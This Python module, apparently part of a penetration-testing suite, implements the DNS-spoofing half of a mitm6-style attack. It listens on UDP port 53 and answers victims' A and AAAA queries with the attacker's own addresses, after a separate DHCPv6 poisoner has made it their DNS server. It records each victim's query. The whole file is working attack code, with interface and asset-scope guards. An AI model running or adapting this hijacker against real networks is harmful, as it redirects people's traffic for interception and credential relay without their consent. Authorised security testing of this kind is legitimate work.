"""Async DNS hijacker that answers A/AAAA pointing victims at us.

Once the DHCPv6 poisoner advertises us as the DNS server, victims send
queries to our IPv6 link-local socket on UDP/53.  This module binds a
plain ``asyncio`` datagram endpoint on UDP/53 (both IPv4 and IPv6 so the
suite also catches strays that fall back) and replies with our IPs to
queries that pass the allowlist/blocklist filter.

We deliberately do **not** depend on scapy here — DNS is a normal L4
exchange once the client has chosen us as a server, so a vanilla
asyncio ``DatagramProtocol`` is the right primitive.  Keeping scapy's
blast radius confined to the L2 layer makes the suite easier to test
and reason about.

Public surface
--------------
* ``DNSHijacker.start()`` / ``stop()`` — async lifecycle.
* ``build_dns_response()`` — pure helper, exposed for unit tests so we
  validate the wire format without binding sockets.
"""

from __future__ import annotations

import asyncio
import contextlib
import socket
import struct
from typing import Any

from adscan_internal.rich_output import print_info_debug
from adscan_internal.services.poisoning.interface_scope import InterfaceScope, ScopeDiscards
from adscan_internal.services.mitm6.core import (
    victim_address_in_asset_scope,
    DNSObservation,
    MITM6Callback,
    MITM6Config,
    matches_filter,
)


# ---------------------------------------------------------------------------
# DNS wire format helpers (RFC 1035) — only the slivers we need
# ---------------------------------------------------------------------------

_QTYPE_A = 1
_QTYPE_AAAA = 28
_QCLASS_IN = 1
_RESPONSE_FLAGS = 0x8180  # QR=1, RD=1, RA=1


def _decode_qname(data: bytes, offset: int) -> tuple[str, int]:
    """Decode a DNS qname starting at ``offset``.  No compression support."""

    labels: list[str] = []
    pos = offset
    while pos < len(data):
        length = data[pos]
        if length == 0:
            return ".".join(labels), pos + 1
        if length & 0xC0:
            raise ValueError("DNS compression not expected in queries")
        pos += 1
        if pos + length > len(data):
            raise ValueError("truncated DNS label")
        labels.append(data[pos : pos + length].decode("ascii", errors="replace"))
        pos += length
    raise ValueError("DNS qname not terminated")


def _encode_qname(name: str) -> bytes:
    out = bytearray()
    for label in name.split("."):
        if not label:
            continue
        encoded = label.encode("ascii", errors="replace")
        if len(encoded) > 63:
            raise ValueError(f"DNS label too long: {label!r}")
        out.append(len(encoded))
        out.extend(encoded)
    out.append(0)
    return bytes(out)


def parse_dns_query(data: bytes) -> tuple[int, str, int] | None:
    """Return ``(transaction_id, qname, qtype)`` or ``None`` if unparsable."""

    if len(data) < 12:
        return None
    try:
        tid, flags, qd, _an, _ns, _ar = struct.unpack_from(">HHHHHH", data, 0)
    except struct.error:
        return None
    if flags & 0x8000:
        return None  # already a response
    if qd != 1:
        return None
    try:
        qname, pos = _decode_qname(data, 12)
        qtype, qclass = struct.unpack_from(">HH", data, pos)
    except (ValueError, struct.error):
        return None
    if qclass != _QCLASS_IN:
        return None
    return tid, qname.rstrip("."), qtype


def build_dns_response(
    *,
    transaction_id: int,
    qname: str,
    qtype: int,
    rdata: bytes,
    ttl: int = 60,
) -> bytes:
    """Build a single-answer DNS response with no compression."""

    header = struct.pack(">HHHHHH", transaction_id, _RESPONSE_FLAGS, 1, 1, 0, 0)
    encoded_name = _encode_qname(qname)
    question = encoded_name + struct.pack(">HH", qtype, _QCLASS_IN)
    answer = (
        encoded_name
        + struct.pack(">HHIH", qtype, _QCLASS_IN, ttl, len(rdata))
        + rdata
    )
    return header + question + answer


# ---------------------------------------------------------------------------
# Hijacker
# ---------------------------------------------------------------------------

class _DNSDatagramProtocol(asyncio.DatagramProtocol):
    """Plain asyncio endpoint, used where the arrival interface is not reported."""

    def __init__(self, hijacker: "DNSHijacker", listener: "_Listener") -> None:
        self._hijacker = hijacker
        self._listener = listener

    def datagram_received(self, data: bytes, addr: tuple) -> None:  # type: ignore[override]
        self._hijacker._on_datagram(self._listener, data, addr, None)


class _Listener:
    """One UDP/53 socket of the hijacker and the interface scope it answers in."""

    def __init__(self, sock: Any, scope: InterfaceScope, socket_scope: dict[str, bool]) -> None:
        self.sock = sock
        self.scope = scope
        self.socket_scope = socket_scope
        self.transport: Any = None


class _DatagramSink:
    """Feeds the arrival-interface endpoint's datagrams to the hijacker."""

    def __init__(self, hijacker: "DNSHijacker", listener: _Listener) -> None:
        self._hijacker = hijacker
        self._listener = listener

    def put_nowait(self, item: tuple) -> None:
        if len(item) != 4:
            return  # (None, exc): the socket was closed under the reader
        _sock, data, addr, arrival_ifindex = item
        self._hijacker._on_datagram(self._listener, data, addr, arrival_ifindex)


def _interface_index(interface_name: str) -> int | None:
    from adscan_core.pal import net as pal_net  # noqa: PLC0415

    try:
        return pal_net.interface_index(interface_name)
    except Exception:  # noqa: BLE001 - no index, the source check stands alone
        return None


def _interface_networks(interface_name: str, *, ipv6: bool) -> list[str]:
    from adscan_core.pal import net as pal_net  # noqa: PLC0415

    try:
        if ipv6:
            return list(pal_net.interface_ipv6_networks_for(interface_name) or [])
        return list(pal_net.interface_ipv4_networks_for(interface_name) or [])
    except Exception:  # noqa: BLE001 - unreadable networks answer nothing
        return []


def _scope_socket(sock: Any, interface_name: str, ips: list[str]) -> dict[str, bool]:
    """Tie ``sock`` to the interface; returns which restrictions held."""

    from asysocks.unicomm.server import scope_udp_socket_to_interface  # noqa: PLC0415

    try:
        return dict(scope_udp_socket_to_interface(sock, interface_name, ips))
    except Exception:  # noqa: BLE001 - an unscoped socket still passes the per-datagram check
        return {}


class DNSHijacker:
    """Listen on UDP/53 (IPv4 + IPv6) of one interface and spoof A/AAAA replies.

    Each socket is bound to the interface's own address and tied to the
    interface, and every datagram passes the interface scope (arrival
    interface, then a source on the interface's own networks) before it is
    read as a query. What fails it is discarded unanswered and only counted.
    """

    def __init__(
        self,
        config: MITM6Config,
        observation_callback: MITM6Callback = None,
    ) -> None:
        self._config = config
        self._observation_callback = observation_callback
        self._listeners: list[_Listener] = []
        self._loop: asyncio.AbstractEventLoop | None = None
        self._discards = ScopeDiscards("mitm6 dns")

    async def start(self) -> None:
        """Bind UDP/53 IPv4 and IPv6 (link-local-scoped)."""

        self._loop = asyncio.get_event_loop()
        await self._bind_v4()
        await self._bind_v6()

    async def stop(self) -> None:
        """Close every transport (best-effort)."""

        for listener in self._listeners:
            with contextlib.suppress(Exception):
                if listener.transport is not None:
                    listener.transport.close()
        self._listeners.clear()
        self._discards.summarize(final=True)

    # -- bind helpers -----------------------------------------------------

    def _build_scope(self, socket_scope: dict[str, bool], *, ipv6: bool) -> InterfaceScope:
        """The interface scope of one socket.

        The arrival interface is compared when the kernel reports it per
        datagram; an IPv6 socket also knows it for a link-local source, whose
        address carries the interface it arrived on.
        """

        name = self._config.interface_name
        knows_arrival = bool(socket_scope.get("arrival_interface")) or ipv6
        return InterfaceScope.build(
            name,
            ifindex=_interface_index(name) if knows_arrival else None,
            networks=_interface_networks(name, ipv6=ipv6),
            ipv6_link_local=ipv6,
        )

    async def _listen(self, sock: Any, socket_scope: dict[str, bool], *, ipv6: bool) -> _Listener:
        from asysocks.unicomm.server import interface_udp_endpoint  # noqa: PLC0415

        listener = _Listener(sock, InterfaceScope.build("", ifindex=None, networks=()), socket_scope)
        endpoint = interface_udp_endpoint(
            sock, _DatagramSink(self, listener), socket_scope, self._loop
        )
        if endpoint is not None:
            listener.transport = endpoint
        else:
            transport, _ = await self._loop.create_datagram_endpoint(  # type: ignore[union-attr]
                lambda: _DNSDatagramProtocol(self, listener), sock=sock
            )
            listener.transport = transport
        listener.scope = self._build_scope(socket_scope, ipv6=ipv6)
        self._listeners.append(listener)
        return listener

    async def _bind_v4(self) -> None:
        if self._config.our_ipv4 is None:
            return
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.setblocking(False)
        socket_scope = _scope_socket(sock, self._config.interface_name, [self._config.our_ipv4])
        sock.bind((self._config.our_ipv4, 53))
        listener = await self._listen(sock, socket_scope, ipv6=False)
        print_info_debug(
            f"mitm6 dns: listening on {self._config.our_ipv4}:53 (v4); "
            f"{listener.scope.describe()}"
        )

    async def _bind_v6(self) -> None:
        if self._config.our_ipv6_linklocal is None:
            return
        sock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.setblocking(False)
        socket_scope = _scope_socket(sock, self._config.interface_name, [])
        # IPv6 link-local needs %iface scope to bind correctly.
        scoped_addr = f"{self._config.our_ipv6_linklocal}%{self._config.interface_name}"
        addrinfo = socket.getaddrinfo(
            scoped_addr, 53, socket.AF_INET6, socket.SOCK_DGRAM
        )
        sock.bind(addrinfo[0][4])
        listener = await self._listen(sock, socket_scope, ipv6=True)
        print_info_debug(
            f"mitm6 dns: listening on {self._config.our_ipv6_linklocal} port 53 (v6); "
            f"{listener.scope.describe()}"
        )

    # -- datagram handling -------------------------------------------------

    def _on_datagram(
        self,
        listener: _Listener,
        data: bytes,
        addr: tuple,
        arrival_ifindex: int | None,
    ) -> None:
        """Check the interface scope, then answer on the socket it arrived on."""

        source = str(addr[0])
        if arrival_ifindex is None and len(addr) >= 4 and addr[3]:
            # An IPv6 link-local source carries the interface it arrived on.
            arrival_ifindex = int(addr[3])
        refusal = listener.scope.refusal(source, arrival_ifindex=arrival_ifindex)
        if refusal is not None:
            self._discards.record(source_ip=source, reason=refusal)
            return
        reply = self._build_reply_for(data, addr)
        if reply is None:
            return
        with contextlib.suppress(OSError):
            listener.sock.sendto(reply, addr)

    # -- reply construction ----------------------------------------------

    def _build_reply_for(self, data: bytes, addr: tuple) -> bytes | None:
        parsed = parse_dns_query(data)
        if parsed is None:
            return None
        tid, qname, qtype = parsed
        victim_ip = addr[0]
        if not victim_address_in_asset_scope(victim_ip):
            return None
        if not matches_filter(
            qname,
            allowlist=self._config.dns_allowlist,
            blocklist=self._config.dns_blocklist,
        ):
            return None

        if qtype == _QTYPE_A:
            if self._config.our_ipv4 is None:
                return None
            rdata = socket.inet_pton(socket.AF_INET, self._config.our_ipv4)
            answer_label = self._config.our_ipv4
        elif qtype == _QTYPE_AAAA:
            if self._config.our_ipv6_linklocal is None:
                return None
            rdata = socket.inet_pton(
                socket.AF_INET6, self._config.our_ipv6_linklocal
            )
            answer_label = self._config.our_ipv6_linklocal
        else:
            return None

        reply = build_dns_response(
            transaction_id=tid, qname=qname, qtype=qtype, rdata=rdata
        )
        self._emit(
            DNSObservation(
                qname=qname,
                qtype="A" if qtype == _QTYPE_A else "AAAA",
                victim_ip=victim_ip,
                answer=answer_label,
            )
        )
        return reply

    def _emit(self, observation: DNSObservation) -> None:
        cb = self._observation_callback
        loop = self._loop
        if cb is None or loop is None:
            return
        # Already on the loop thread (DatagramProtocol callback) — schedule directly.
        with contextlib.suppress(Exception):
            asyncio.ensure_future(cb(observation), loop=loop)


__all__ = [
    "DNSHijacker",
    "build_dns_response",
    "parse_dns_query",
]


# Quiet linter: ``Any`` import shows up unused; keep the alias around for
# subclasses that introspect the protocol.
_ = Any
